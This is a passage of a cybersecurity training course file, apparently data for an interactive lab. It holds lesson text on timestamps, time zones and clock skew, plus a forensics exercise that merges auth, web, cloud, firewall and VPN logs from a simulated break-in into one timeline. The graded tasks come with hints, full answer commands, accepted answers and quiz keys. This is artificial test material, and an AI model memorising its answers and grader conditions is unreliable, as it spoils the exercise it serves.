</tr>
<tr>
<td>Unix time</td>
<td><code>1794968232</code></td>
<td>Databases, tokens</td>
</tr>
<tr>
<td>Milliseconds</td>
<td><code>1794968232000</code></td>
<td>JavaScript, many apps</td>
</tr>
</tbody></table></div>
<p><strong>UTC</strong> is the time that all zones refer to. The <strong>offset</strong> says how far the local clock is ahead of it. <code>+05:30</code> means: this clock shows five and a half hours more than UTC. So you subtract: 07:47 minus 5:30 is 02:17. With <code>-0500</code> you add five hours. Look at the date too, it may change.</p>
<p><code>Z</code> at the end means UTC. ISO 8601 has another advantage: the biggest unit comes first, so a plain <code>sort</code> puts the lines in the right order.</p>
<h2 id="s-the-command-date">The command date</h2>
<p><code>date</code> can read nearly all of these forms, and write any other one:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>date -u</code></td>
<td>Now, in UTC</td>
</tr>
<tr>
<td><code>date -u +%FT%TZ</code></td>
<td>Now, in ISO form</td>
</tr>
<tr>
<td><code>date -u -d &quot;TEXT&quot;</code></td>
<td>Read this time, and show it in UTC</td>
</tr>
<tr>
<td><code>date -u -d @1794968232</code></td>
<td>The same for seconds since 1970</td>
</tr>
<tr>
<td><code>date -u -d &quot;TEXT&quot; +%s</code></td>
<td>Write it as seconds since 1970</td>
</tr>
<tr>
<td><code>TZ=Asia/Kolkata date -d &quot;TEXT&quot;</code></td>
<td>Show it on the clocks of that zone</td>
</tr>
</tbody></table></div>
<p>The part behind <code>+</code> is a pattern for the output:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Code</th>
<th>Means</th>
<th>Code</th>
<th>Means</th>
</tr>
</thead>
<tbody><tr>
<td><code>%F</code></td>
<td>2026-11-18</td>
<td><code>%T</code></td>
<td>02:17:12</td>
</tr>
<tr>
<td><code>%Y %m %d</code></td>
<td>Year, month, day</td>
<td><code>%H %M %S</code></td>
<td>Hour, minute, second</td>
</tr>
<tr>
<td><code>%s</code></td>
<td>Seconds since 1970</td>
<td><code>%Z %z</code></td>
<td>Zone, offset</td>
</tr>
<tr>
<td><code>%b</code></td>
<td>Nov</td>
<td><code>%a</code></td>
<td>Wed</td>
</tr>
</tbody></table></div>
<p><code>date</code> does not know the form <code>18/Nov/2026:02:17:12</code> of web servers, and not <code>18.11.2026</code>. You have to rearrange these first. And 11/12/2026 is always November for <code>date</code>, because it reads the American order.</p>
<p>These commands work with GNU date on Linux. A Mac has another version, with other options.</p>
<h2 id="s-unix-time">Unix time</h2>
<p>Computers often count the seconds since 1 January 1970, 00:00 UTC. This number is the same in every zone, and you can calculate with it: the difference of two numbers is the length in seconds.</p>
<p>Today&#39;s values have 10 digits. With 13 digits, they are <strong>milliseconds</strong>: divide by 1000 first. In jq: <code>.ts / 1000 | floor | todate</code>.</p>
<h2 id="s-local-time-and-its-traps">Local time and its traps</h2>
<p>A <strong>time zone</strong> is more than an offset. It is a set of rules for one place: Europe/Amsterdam is one hour ahead of UTC in winter and two hours in summer. So always use the name of a place, such as <code>Europe/Amsterdam</code> or <code>Asia/Kolkata</code>. Short names are dangerous: IST can mean India, Ireland or Israel.</p>
<p>If a log has local time without a zone, find out where the machine stands, and tell <code>date</code>:</p>
<pre><code>date -u -d &#39;TZ=&quot;Europe/Amsterdam&quot; 2026-11-18 03:16:40&#39;
</code></pre>
<p>Twice a year, the clocks change. In 2026, this happens in most of Europe on 29 March and 25 October:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Day</th>
<th>What happens</th>
<th>Danger</th>
</tr>
</thead>
<tbody><tr>
<td>Spring</td>
<td>02:00 becomes 03:00</td>
<td>Times between do not exist. The day has 23 hours</td>
</tr>
<tr>
<td>Autumn</td>
<td>03:00 becomes 02:00 again</td>
<td>Every time between appears twice. The day has 25 hours</td>
</tr>
</tbody></table></div>
<p>In autumn, a log in local time can seem to jump back. India, China, Japan and most countries near the equator do not change their clocks.</p>
<h2 id="s-a-missing-year">A missing year</h2>
<p>The old form of syslog has no year. For the current log, nobody notices. For an old file, look at its date with <code>ls -l</code>: the last line cannot be newer than the file. If December comes before January in the same file, December belongs to the year before. <code>sort</code> does not know that, and puts January first or last, depending on the letters.</p>
<h2 id="s-a-wrong-clock">A wrong clock</h2>
<p>Computers ask a time server for the right time, with the protocol <strong>NTP</strong>. If that does not work, the clock drifts, some seconds per day or more. In an investigation, you note the difference and correct it by calculation. You never change the original log.</p>
<ol>
<li>At the same moment, note what the machine shows and what the right time is.</li>
<li>Machine minus right time is the <strong>skew</strong>. Positive means that the clock runs ahead.</li>
<li>Subtract the skew from every time of this machine.</li>
</ol>
<pre><code>date -u -d &quot;2026-11-18 02:28:44 UTC - 252 seconds&quot;
</code></pre>
<p>Write it into your report: &quot;The kiosk was 252 seconds ahead. All times are corrected.&quot;</p>
<p>Some intruders change the clock on purpose, or the time of a file, which is called <strong>timestomping</strong>. That is why you compare several sources.</p>
<h2 id="s-a-whole-file">A whole file</h2>
<p>One line at a time is slow. sed rearranges the form of web servers. This works directly, because its times are already in UTC (<code>+0000</code>):</p>
<pre><code>sed -E &#39;s/.*\\[([0-9]+)\\/Nov\\/([0-9]+):([0-9:]+) \\+0000\\] /\\2-11-\\1T\\3Z /&#39; web.log
</code></pre>
<p>For other zones, let <code>date</code> do the work for each line:</p>
<pre><code>while read -r t rest; do
    echo &quot;$(date -u -d &quot;$t&quot; +%FT%TZ) $rest&quot;
done &lt; vpn.log
</code></pre>
<p>This starts a program for every line. For thousands of lines, use awk with <code>mktime</code>, or a language such as Python.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://www.rfc-editor.org/rfc/rfc3339" target="_blank" rel="noopener noreferrer">RFC 3339: date and time on the internet</a></li>
<li><a href="https://www.gnu.org/software/coreutils/manual/html_node/Date-input-formats.html" target="_blank" rel="noopener noreferrer">GNU coreutils: date input formats</a></li>
<li><a href="https://www.iana.org/time-zones" target="_blank" rel="noopener noreferrer">The time zone database</a></li>
</ul>
`,module:"27-text"},{schema_version:1,id:"13-timeline",title:"One timeline from many logs",summary:"Five systems saw five pieces of one night. Bring them into one form, sort them, and read the story that no single log can tell.",track:"core",difficulty:"advanced",estimated_minutes:60,tags:["timeline","forensics","logs","awk","jq"],objectives:["Bring different logs into one simple form","Sum up repeated events","Merge and check a timeline","Read a story from it and find the holes"],standards:{mitre_attack:["T1110.001","T1078","T1041","T1070"],nist:["SP 800-86","SP 800-61"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["text"],data:["night"],files:[{path:"/home/learner/tl",dir:!0}],apps:["terminal","timeline","editor","files","guide"],open:["terminal"],banner:!1,notify:{title:"From: Mary",body:"In one hour, I have to explain last night to the management. Please make one timeline from all logs in ~/logs. Put the pieces into ~/tl, as CSV: time,source,host,event.",icon:"report"}},checks:[{id:"auth",title:"From `auth.log`, bring the login of martin with a password and his session (3 lines) into the form `time,source,host,event`, as `~/tl/auth.csv`",detail:"Time as `2026-11-18T02:15:04Z`, source `auth`, host `gw01`, then the message.",type:"simulated_state",condition:"has(/home/learner/tl/auth.csv, /^2026-11-18T02:15:04Z,auth,gw01,.*Accepted password for martin/m) && has(/home/learner/tl/auth.csv, /^2026-11-18T02:15:04Z,auth,gw01,.*opened/m) && has(/home/learner/tl/auth.csv, /^2026-11-18T02:41:39Z,auth,gw01,.*closed/m) && !has(/home/learner/tl/auth.csv, /publickey/)",see:{t:"The tool for each kind",id:"s-the-tool-for-each-kind"},near:[{k:"if",cond:"has(/home/learner/tl/auth.csv, /^Nov/m)",html:"The time has to be in the form 2026-11-18T02:15:04Z. Build it from <code>$2</code> and <code>$3</code>."},{k:"if",cond:"has(/home/learner/tl/auth.csv, /T\\d\\d:\\d\\d:\\d\\d,/)",html:"The <code>Z</code> for UTC is missing behind the time."},{k:"if",cond:"has(/home/learner/tl/auth.csv, /gw01,(Accepted|pam\\S*)$/m)",html:"Only the first word of the message is there. Collect the rest with a loop."}],hints:["Which lines do you need? <code>grep martin logs/auth.log | grep -E &#39;Accepted password|session&#39;</code>.","The time is <code>&quot;2026-11-&quot; $2 &quot;T&quot; $3 &quot;Z&quot;</code>. Then come <code>,auth,gw01,</code> and the message.","<code>awk &#39;/martin/ &amp;&amp; /Accepted password|session/ {m = $6; for (i = 7; i &lt;= NF; i++) m = m &quot; &quot; $i; print &quot;2026-11-&quot; $2 &quot;T&quot; $3 &quot;Z,auth,gw01,&quot; m}&#39; logs/auth.log &gt; ~/tl/auth.csv</code>"],learnHtml:"Start with the login. syslog writes the month as a word and no year, so you write that part yourself. The message has a different length each time. A loop puts its words together again, from field 6 to the end.",answer:{cmds:[`awk '/martin/ && /Accepted password|session/ {m = $6; for (i = 7; i <= NF; i++) m = m " " $i; print "2026-11-" $2 "T" $3 "Z,auth,gw01," m}' logs/auth.log > ~/tl/auth.csv`,"cat ~/tl/auth.csv"]},titleHtml:"From <code>auth.log</code>, bring the login of martin with a password and his session (3 lines) into the form <code>time,source,host,event</code>, as <code>~/tl/auth.csv</code>",detailHtml:"Time as <code>2026-11-18T02:15:04Z</code>, source <code>auth</code>, host <code>gw01</code>, then the message."},{id:"sum",title:"Before the login, somebody guessed. Add **one** line to `auth.csv`: the time of the first failed password for martin, and how many there were",type:"simulated_state",condition:"has(/home/learner/tl/auth.csv, /^2026-11-18T02:14:02Z,auth,gw01,.*\\b26\\b/m) && !has(/home/learner/tl/auth.csv, /Failed password for martin from.*\\n.*Failed password for martin from/)",see:{t:"Choose and sum up",id:"s-choose-and-sum-up"},near:[{k:"if",cond:"has(/home/learner/tl/auth.csv, /26 failed/) && !has(/home/learner/tl/auth.csv, /Accepted/)",html:"The three other lines are gone. Use <code>&gt;&gt;</code> to add a line, <code>&gt;</code> replaces the file."},{k:"if",cond:"has(/home/learner/tl/auth.csv, /\\D27\\D.*failed/i)",html:"One line too many. Count only the failures for martin."},{k:"if",cond:"has(/home/learner/tl/auth.csv, /02:14:\\d\\dZ.*26/) && !has(/home/learner/tl/auth.csv, /02:14:02Z/)",html:"This is the time of another line. Take the first one, 02:14:02."}],hints:["<code>if (!n++) t = $3</code> remembers the time only for the first line, and counts all of them.","At the <code>END</code>, print the time, <code>,auth,gw01,</code> and the number.","<code>awk &#39;/Failed password for martin/ {if (!n++) t = $3} END {print &quot;2026-11-18T&quot; t &quot;Z,auth,gw01,&quot; n &quot; failed passwords for martin&quot;}&#39; logs/auth.log &gt;&gt; ~/tl/auth.csv</code>"],learnHtml:"26 lines with the same text do not tell more than one line with a number. Keep the time of the first one, because it says when the attack began. <code>&gt;&gt;</code> adds the line to your file.",answer:{cmds:[`awk '/Failed password for martin/ {if (!n++) t = $3} END {print "2026-11-18T" t "Z,auth,gw01," n " failed passwords for martin"}' logs/auth.log >> ~/tl/auth.csv`]},titleHtml:"Before the login, somebody guessed. Add <strong>one</strong> line to <code>auth.csv</code>: the time of the first failed password for martin, and how many there were"},{id:"web",title:"From `access.log`: what 198.51.100.201 did, without the many requests to `/api/`. Write `~/tl/web.csv`, with source `web` and host `web01`",type:"simulated_state",condition:"lines(/home/learner/tl/web.csv, 4) && has(/home/learner/tl/web.csv, /^2026-11-18T02:17:12Z,web,web01,.*POST \\/login/m) && has(/home/learner/tl/web.csv, /^2026-11-18T02:24:33Z,web,web01,.*customers\\.csv/m)",see:{t:"The tool for each kind",id:"s-the-tool-for-each-kind"},near:[{k:"if",cond:"has(/home/learner/tl/web.csv, /\\/api\\//)",html:"Leave out the requests to <code>/api/</code>, with <code>grep -v /api/</code>."},{k:"if",cond:"has(/home/learner/tl/web.csv, /^198/)",html:"These lines have not changed, so the pattern does not fit. Compare each part with a line of the log."}],hints:["First only choose: <code>grep -F 198.51.100.201 logs/access.log | grep -v /api/</code>.","Then the sed command from the lesson. Its groups are day, year, time, request and status.","<code>grep -F 198.51.100.201 logs/access.log | grep -v /api/ | sed -E &#39;s/.*\\[([0-9]+)\\/Nov\\/([0-9]+):([0-9:]+) [^]]*\\] &quot;([^&quot;]*)&quot; ([0-9]+) .*/\\2-11-\\1T\\3Z,web,web01,\\4 \\5/&#39; &gt; ~/tl/web.csv</code>"],learnHtml:"80 requests to <code>/api/</code> are one automatic row, so leave them out here. The four others change the story: the page with the form, the login, the download, the logout. sed takes the pieces out and puts them into the new order.",answer:{cmds:[`grep -F 198.51.100.201 logs/access.log | grep -v /api/ | sed -E 's/.*\\[([0-9]+)\\/Nov\\/([0-9]+):([0-9:]+) [^]]*\\] "([^"]*)" ([0-9]+) .*/\\2-11-\\1T\\3Z,web,web01,\\4 \\5/' > ~/tl/web.csv`]},titleHtml:"From <code>access.log</code>: what 198.51.100.201 did, without the many requests to <code>/api/</code>. Write <code>~/tl/web.csv</code>, with source <code>web</code> and host <code>web01</code>"},{id:"cloud",title:"From `cloud.json`: every event of this address. Write `~/tl/cloud.csv`, with source `cloud`, the account as host, and action and resource as event",type:"simulated_state",condition:'lines(/home/learner/tl/cloud.csv, 25) && has(/home/learner/tl/cloud.csv, /^"?2026-11-18T01:23:50Z"?,"?cloud"?,"?svc-deploy"?,"?iam\\.CreateAccessKey/m)',see:{t:"The tool for each kind",id:"s-the-tool-for-each-kind"},near:[{k:"if",cond:'has(/home/learner/tl/cloud.csv, /^"20[^"]*,/)',html:"The whole line stands in quotes. Add <code>-r</code>."},{k:"if",cond:"has(/home/learner/tl/cloud.csv, /,10\\.20\\.|svc-backup/)",html:"These are normal events. Choose only those from 198.51.100.201."},{k:"if",cond:"has(/home/learner/tl/cloud.csv, /,gw01,|,cloud,cloud,/)",html:"The third column should be the account: <code>.user.name</code>."}],hints:["<code>select</code> chooses the events. Then build an array with four values.","The last one joins two texts: <code>.action + &quot; &quot; + .resource</code>.","<code>jq -r &#39;select(.source_ip == &quot;198.51.100.201&quot;) | [.time, &quot;cloud&quot;, .user.name, .action + &quot; &quot; + .resource] | join(&quot;,&quot;)&#39; logs/cloud.json &gt; ~/tl/cloud.csv</code>"],learnHtml:"For JSON, take jq. An array collects the four columns, and <code>join(&quot;,&quot;)</code> makes one line of it. The account stands in the column host here, because in a cloud there is no machine.",answer:{cmds:[`jq -r 'select(.source_ip == "198.51.100.201") | [.time, "cloud", .user.name, .action + " " + .resource] | join(",")' logs/cloud.json > ~/tl/cloud.csv`]},titleHtml:"From <code>cloud.json</code>: every event of this address. Write <code>~/tl/cloud.csv</code>, with source <code>cloud</code>, the account as host, and action and resource as event"},{id:"fw",title:"From `fw.log`: the uploads of the kiosk (10.20.4.112) with more than 10 million bytes. Write `~/tl/fw.csv`, with source `fw` and host `kiosk-3`",type:"simulated_state",condition:"lines(/home/learner/tl/fw.csv, 9) && has(/home/learner/tl/fw.csv, /^2026-11-18T01:12:40Z,fw,kiosk-3,.*31457280/m)",see:{t:"The tool for each kind",id:"s-the-tool-for-each-kind"},near:[{k:"if",cond:"exists(/home/learner/tl/fw.csv) && !lines(/home/learner/tl/fw.csv, 9)",html:"There should be nine lines, one for each big upload."}],hints:["<code>-F&#39;[ =]&#39;</code> gives you the source in field 8, the target in field 10, the bytes in field 14.","Choose with <code>$8 == &quot;10.20.4.112&quot; &amp;&amp; $14 &gt; 10000000</code>.","<code>awk -F&#39;[ =]&#39; &#39;$8 == &quot;10.20.4.112&quot; &amp;&amp; $14 &gt; 10000000 {print $1 &quot;,fw,kiosk-3,&quot; $14 &quot; bytes to &quot; $10}&#39; logs/fw.log &gt; ~/tl/fw.csv</code>"],learnHtml:"You know this one from lab 7. The time is already perfect, so you only choose and rearrange. If you want, give the bytes a unit. The number should stay visible.",answer:{cmds:[`awk -F'[ =]' '$8 == "10.20.4.112" && $14 > 10000000 {print $1 ",fw,kiosk-3," $14 " bytes to " $10}' logs/fw.log > ~/tl/fw.csv`]},titleHtml:"From <code>fw.log</code>: the uploads of the kiosk (10.20.4.112) with more than 10 million bytes. Write <code>~/tl/fw.csv</code>, with source <code>fw</code> and host <code>kiosk-3</code>"},{id:"vpn",title:"From `vpn.log`: all three lines, in UTC. Write `~/tl/vpn.csv`, with source and host `vpn`",type:"simulated_state",condition:"lines(/home/learner/tl/vpn.csv, 3) && has(/home/learner/tl/vpn.csv, /^2026-11-18T02:11:30Z,vpn,vpn,.*connected/m) && has(/home/learner/tl/vpn.csv, /^2026-11-18T02:43:10Z,vpn,vpn,.*disconnected/m)",see:{t:"The tool for each kind",id:"s-the-tool-for-each-kind"},near:[{k:"if",cond:"has(/home/learner/tl/vpn.csv, /T07:41:30/)",html:"That is the time in India. Convert it with <code>date -u -d</code>."},{k:"if",cond:"has(/home/learner/tl/vpn.csv, /vpn,vpn,vpn /)",html:"The word vpn stands there once too often. Read it into a variable of its own: <code>read -r t s rest</code>."}],hints:["<code>while read -r t s rest</code> takes the time, the word vpn, and the rest of the line.","In the loop: <code>echo &quot;$(date -u -d &quot;$t&quot; +%FT%TZ),vpn,vpn,$rest&quot;</code>.","<code>while read -r t s rest; do echo &quot;$(date -u -d &quot;$t&quot; +%FT%TZ),vpn,vpn,$rest&quot;; done &lt; logs/vpn.log &gt; ~/tl/vpn.csv</code>"],learnHtml:"This log has the clock of India. If you forget to convert it, the first event of the evening lands after breakfast. A loop reads each line and lets <code>date</code> calculate.",answer:{cmds:['while read -r t s rest; do echo "$(date -u -d "$t" +%FT%TZ),vpn,vpn,$rest"; done < logs/vpn.log > ~/tl/vpn.csv']},titleHtml:"From <code>vpn.log</code>: all three lines, in UTC. Write <code>~/tl/vpn.csv</code>, with source and host <code>vpn</code>"},{id:"merge",title:"Merge all pieces into `~/timeline.csv`: the header `time,source,host,event`, then all events in order",type:"simulated_state",condition:'has(/home/learner/timeline.csv, /^time,source,host,event\\n"?2026-11-18T01:12:40Z/) && has(/home/learner/timeline.csv, /\\n"?2026-11-18T02:43:10Z"?,[^\\n]*\\n$/) && has(/home/learner/timeline.csv, /01:23:52Z[^\\n]*\\n"?2026-11-18T01:24:10Z[^\\n]*\\n"?2026-11-18T01:25:28Z[^\\n]*\\n"?2026-11-18T02:11:30Z/)',see:{t:"Merge and check",id:"s-merge-and-check"},near:[{k:"if",cond:"exists(/home/learner/timeline.csv) && !has(/home/learner/timeline.csv, /^time,source,host,event/)",html:"The first line should be the header. If it was sorted with the others, it stands at the end now."},{k:"if",cond:"has(/home/learner/timeline.csv, /^time/) && !has(/home/learner/timeline.csv, /vpn/)",html:"One of the pieces is missing. Is everything in <code>~/tl</code>?"},{k:"if",cond:"exists(/home/learner/tl/timeline.csv)",html:"Do not write the result into <code>~/tl</code>, or the next merge will read it again. It belongs into your home folder."}],hints:["<code>cat ~/tl/*.csv | sort</code> is the main part.","<code>(echo time,source,host,event; cat ~/tl/*.csv | sort)</code> writes the header first.","<code>(echo time,source,host,event; cat ~/tl/*.csv | sort) &gt; ~/timeline.csv</code>"],learnHtml:"Now the reward for your work: one sort, and five systems stand in the right order. The header may not be sorted with the rest, so write it first. The brackets collect the output of both commands.",answer:{cmds:["(echo time,source,host,event; cat ~/tl/*.csv | sort) > ~/timeline.csv"]},titleHtml:"Merge all pieces into <code>~/timeline.csv</code>: the header <code>time,source,host,event</code>, then all events in order"},{id:"view",title:"Open it in the **Timeline Viewer**. It must show all five sources, and have nothing to complain about",type:"simulated_state",condition:"tl-file ~ /timeline/ && tl-ok && tl-sources >= 5",see:{t:"Merge and check",id:"s-merge-and-check"},near:[{k:"if",cond:"tl-file ~ /^tl/",html:"That is only one piece. Choose <code>timeline.csv</code> in the list."},{k:"if",cond:"tl-file ~ /timeline/ && !tl-ok",html:"The viewer has a complaint. Read the yellow line at the top, and repair the piece."},{k:"if",cond:"tl-file ~ /timeline/ && tl-ok && tl-sources < 5",html:"It is in order, but one of the five sources is missing. Look into <code>~/tl</code>."}],hints:["Open the <strong>Timeline Viewer</strong> on the desktop.","Choose <code>timeline.csv</code> at the top left. If it is not in the list, press <strong>Reload</strong>.","It should say that all events are in order. If it shows a warning, repair the piece in <code>~/tl</code> and merge again."],learnHtml:"The viewer shows one row for each source. You see at once which system was busy when, and it checks the form for you: is there a zone on every time, and is everything in order?",answer:{steps:["It should say that all events are in order.","If it shows a warning, repair the piece in <code>~/tl</code> and merge again."]},titleHtml:"Open it in the <strong>Timeline Viewer</strong>. It must show all five sources, and have nothing to complain about"},{id:"first",title:"What was the very first thing that happened? Name the host",type:"answer_submitted",prompt:"Host",accept:["kiosk-3","kiosk","the kiosk"],see:{t:"Read the story",id:"s-read-the-story"},near:[{k:"ans",v:"vpn",html:"That came an hour later."},{k:"ans",v:"gw01",html:"The gateway comes much later. Look at the first line of the timeline."},{k:"ans",v:"svc-deploy",html:"Close! That was the second trace, at 01:20:11."}],hints:["Look at the first line below the header.","<code>head -2 ~/timeline.csv</code>. The third column is the host.","The first event belongs to <strong>kiosk-3</strong>, at 01:12:40."],learnHtml:"Everybody talked about the login on the gateway. But the first line of the timeline is something else: a machine in the lobby that sends out files, one hour earlier. Without the timeline, nobody would have connected the two.",answer:{v:"kiosk-3"},titleHtml:"What was the very first thing that happened? Name the host"},{id:"guess",title:"The password of martin was guessed at 02:15. Was that the beginning of the break-in? Which account was already in use by the stranger before?",type:"answer_submitted",prompt:"Account",accept:["svc-deploy"],see:{t:"Read the story",id:"s-read-the-story"},near:[{k:"ans",v:"martin",html:"His password was guessed at 02:15. Which account was used before that?"},{k:"ans",v:"support-tmp",html:"This one was created by the stranger. With which account?"}],hints:["Look at the events before 02:14. Which account did the stranger use in the cloud?","It is in the column host of the lines with cloud.","Since 01:20:11, the stranger used <strong>svc-deploy</strong>."],learnHtml:"If you only repair what you noticed first, the stranger stays. The timeline shows two ways in, and one of them is older. So the report must say: the key of a service was already stolen before.",answer:{v:"svc-deploy"},titleHtml:"The password of martin was guessed at 02:15. Was that the beginning of the break-in? Which account was already in use by the stranger before?"},{id:"mins",title:"How many full minutes passed from the guessed login to the download of the customer list?",type:"answer_submitted",prompt:"Minutes",accept:["9","9 minutes"],see:{t:"Read the story",id:"s-read-the-story"},near:[{k:"ans",v:"10",html:"Not quite. Count only the full minutes."},{k:"ans",v:"7",html:"You counted from the login on the web page. The password was guessed at 02:15:04 on the gateway."}],hints:["The login was at 02:15:04. When was customers.csv sent?","From 02:15:04 to 02:24:33.","These are 9 minutes and 29 seconds, so <strong>9</strong> full minutes."],learnHtml:"Such numbers show how fast you would have to be. If an alarm needs ten minutes, the data are gone. That is an argument for alarms that act on their own.",answer:{v:"9"},titleHtml:"How many full minutes passed from the guessed login to the download of the customer list?"},{id:"hole",title:"The firewall log is silent for half an hour after 03:09:17. A hole is an event too. Add it to `~/timeline.csv`, in the right place, with source `fw` and host `fw01`",type:"simulated_state",condition:'has(/home/learner/timeline.csv, /2026-11-18T02:43:10Z"?,[^\\n]*\\n"?2026-11-18T03:09:17Z"?,"?fw"?,"?fw01"?,[^\\n]+/)',see:{t:"Choose and sum up",id:"s-choose-and-sum-up"},near:[{k:"if",cond:"has(/home/learner/tl/fw.csv, /03:09:17/) && !has(/home/learner/timeline.csv, /03:09:17/)",html:"The piece is right. Now merge everything again."},{k:"if",cond:"has(/home/learner/timeline.csv, /03:09:17Z,fw,kiosk/)",html:"The firewall itself was silent, so the host is <code>fw01</code>."}],hints:["Add a line to <code>~/tl/fw.csv</code>, with the time 2026-11-18T03:09:17Z, and merge again.","<code>echo &quot;2026-11-18T03:09:17Z,fw,fw01,log silent until 03:43:33Z&quot; &gt;&gt; ~/tl/fw.csv</code>","The line above, and then once more <code>(echo time,source,host,event; cat ~/tl/*.csv | sort) &gt; ~/timeline.csv</code>"],learnHtml:"A quiet time and a missing log look the same in a picture. So write the hole down as an event. In a later version, you may be able to add the reason: a restart, a full disk, or a hand.",answer:{cmds:['echo "2026-11-18T03:09:17Z,fw,fw01,log silent until 03:43:33Z" >> ~/tl/fw.csv',"(echo time,source,host,event; cat ~/tl/*.csv | sort) > ~/timeline.csv"]},titleHtml:"The firewall log is silent for half an hour after 03:09:17. A hole is an event too. Add it to <code>~/timeline.csv</code>, in the right place, with source <code>fw</code> and host <code>fw01</code>"},{id:"window",title:"For the slide, Mary wants only the events from 02:10 to 02:30. Write them to `~/window.csv`, with the header",type:"simulated_state",condition:'lines(/home/learner/window.csv, 10) && has(/home/learner/window.csv, /^time,source,host,event\\n"?2026-11-18T02:11:30Z/) && has(/home/learner/window.csv, /2026-11-18T02:25:39Z"?,[^\\n]*\\n?$/)',see:{t:"Merge and check",id:"s-merge-and-check"},near:[{k:"if",cond:"lines(/home/learner/window.csv, 9)",html:"The header is missing. Let the first line through, with <code>NR == 1 ||</code>."},{k:"if",cond:"exists(/home/learner/window.csv) && has(/home/learner/window.csv, /T01:|T02:4/)",html:"There are events outside of the window. Compare with 02:10 and 02:30."}],hints:["awk with a comma as separator, and two comparisons of field 1.","<code>$1 &gt;= &quot;2026-11-18T02:10&quot; &amp;&amp; $1 &lt; &quot;2026-11-18T02:30&quot;</code>, or the first line.","<code>awk -F, &#39;NR == 1 || ($1 &gt;= &quot;2026-11-18T02:10&quot; &amp;&amp; $1 &lt; &quot;2026-11-18T02:30&quot;)&#39; ~/timeline.csv &gt; ~/window.csv</code>"],learnHtml:"A slide has room for ten lines. Because of the ISO form, you can compare times as text, even without the seconds. <code>NR == 1</code> lets the header through.",answer:{cmds:[`awk -F, 'NR == 1 || ($1 >= "2026-11-18T02:10" && $1 < "2026-11-18T02:30")' ~/timeline.csv > ~/window.csv`]},titleHtml:"For the slide, Mary wants only the events from 02:10 to 02:30. Write them to <code>~/window.csv</code>, with the header"}],flags:[],quiz:[{id:"q1",prompt:"Why do you bring every log into the same few columns first?",options:["Because the original logs can then be deleted to save space","To make the files smaller","Because awk cannot read more than four columns of a line","So that one plain sort puts the events of all systems in order"],correct:3,explanation:"Time first, in ISO form and UTC. Then sorting by text is sorting by time. The originals stay untouched.",promptHtml:"Why do you bring every log into the same few columns first?",optionsHtml:["Because the original logs can then be deleted to save space","To make the files smaller","Because awk cannot read more than four columns of a line","So that one plain sort puts the events of all systems in order"],explHtml:"Time first, in ISO form and UTC. Then sorting by text is sorting by time. The originals stay untouched."},{id:"q2",prompt:"There are 26 failed passwords within one minute. How do they belong into a timeline for the management?",options:["As one line with the beginning and the number","All 26, because every line is evidence","As 26 lines in red, each with its port","Not at all, since they failed"],correct:0,explanation:"A timeline tells a story. The single lines remain in the log, and you say where they are.",promptHtml:"There are 26 failed passwords within one minute. How do they belong into a timeline for the management?",optionsHtml:["As one line with the beginning and the number","All 26, because every line is evidence","As 26 lines in red, each with its port","Not at all, since they failed"],explHtml:"A timeline tells a story. The single lines remain in the log, and you say where they are."},{id:"q3",prompt:"Two events have the same second, but come from two machines. Which one was first?",options:["Always the one from the firewall, because it is closer to the internet","The one that sort prints first","You cannot say, unless you know how exact both clocks are","The one from the machine with the lower address"],correct:2,explanation:"Clocks differ by seconds or more. Say it in the report, instead of guessing an order.",promptHtml:"Two events have the same second, but come from two machines. Which one was first?",optionsHtml:["Always the one from the firewall, because it is closer to the internet","The one that sort prints first","You cannot say, unless you know how exact both clocks are","The one from the machine with the lower address"],explHtml:"Clocks differ by seconds or more. Say it in the report, instead of guessing an order."},{id:"q4",prompt:"What do you do with half an hour without any lines?",options:["Fill it with the usual lines from the day before, and mark them","Write it down as an event, with the time and what is missing","Begin the timeline after it","Leave it out, because nothing happened"],correct:1,explanation:"An empty space looks like a quiet time. Only you know that the log normally is not silent.",promptHtml:"What do you do with half an hour without any lines?",optionsHtml:["Fill it with the usual lines from the day before, and mark them","Write it down as an event, with the time and what is missing","Begin the timeline after it","Leave it out, because nothing happened"],explHtml:"An empty space looks like a quiet time. Only you know that the log normally is not silent."},{id:"q5",prompt:"The timeline shows that the cloud key was used before the password was guessed. What follows from that?",options:["Martin gave away the key himself","A new password for martin alone does not end this","The cloud log is wrong, since it came first","Nothing, these are two different systems"],correct:1,explanation:"There was another way in, earlier. You have to find out how the key got out, otherwise the stranger comes back.",promptHtml:"The timeline shows that the cloud key was used before the password was guessed. What follows from that?",optionsHtml:["Martin gave away the key himself","A new password for martin alone does not end this","The cloud log is wrong, since it came first","Nothing, these are two different systems"],explHtml:"There was another way in, earlier. You have to find out how the key got out, otherwise the stranger comes back."}],groups:[{title:"One form for all",checks:["auth","sum","web","cloud","fw","vpn"]},{title:"Merge",checks:["merge","view"]},{title:"Read it",checks:["first","guess","mins","hole","window"]}],walk:`<ol>
<li>The awk program for <code>auth.log</code>, with <code>&gt; ~/tl/auth.csv</code></li>
<li><code>awk &#39;/Failed password for martin/ {if (!n++) t = $3} END {print &quot;2026-11-18T&quot; t &quot;Z,auth,gw01,&quot; n &quot; failed passwords for martin&quot;}&#39; logs/auth.log &gt;&gt; ~/tl/auth.csv</code></li>
<li><code>grep -F 198.51.100.201 logs/access.log | grep -v /api/ |</code> and the sed command, with <code>&gt; ~/tl/web.csv</code></li>
<li>The jq command, with <code>&gt; ~/tl/cloud.csv</code></li>
<li><code>awk -F&#39;[ =]&#39; &#39;$8 == &quot;10.20.4.112&quot; &amp;&amp; $14 &gt; 10000000 {print $1 &quot;,fw,kiosk-3,&quot; $14 &quot; bytes to &quot; $10}&#39; logs/fw.log &gt; ~/tl/fw.csv</code></li>
<li>The loop with <code>date</code> for <code>vpn.log</code></li>
<li><code>(echo time,source,host,event; cat ~/tl/*.csv | sort) &gt; ~/timeline.csv</code></li>
<li>Timeline Viewer, choose timeline.csv</li>
<li>The first line: the kiosk</li>
<li>svc-deploy, since 01:20:11</li>
<li>02:15:04 to 02:24:33</li>
<li>One line more in <code>~/tl/fw.csv</code>, then merge again</li>
<li><code>awk -F, &#39;NR == 1 || ($1 &gt;= &quot;2026-11-18T02:10&quot; &amp;&amp; $1 &lt; &quot;2026-11-18T02:30&quot;)&#39; ~/timeline.csv &gt; ~/window.csv</code></li>
</ol>
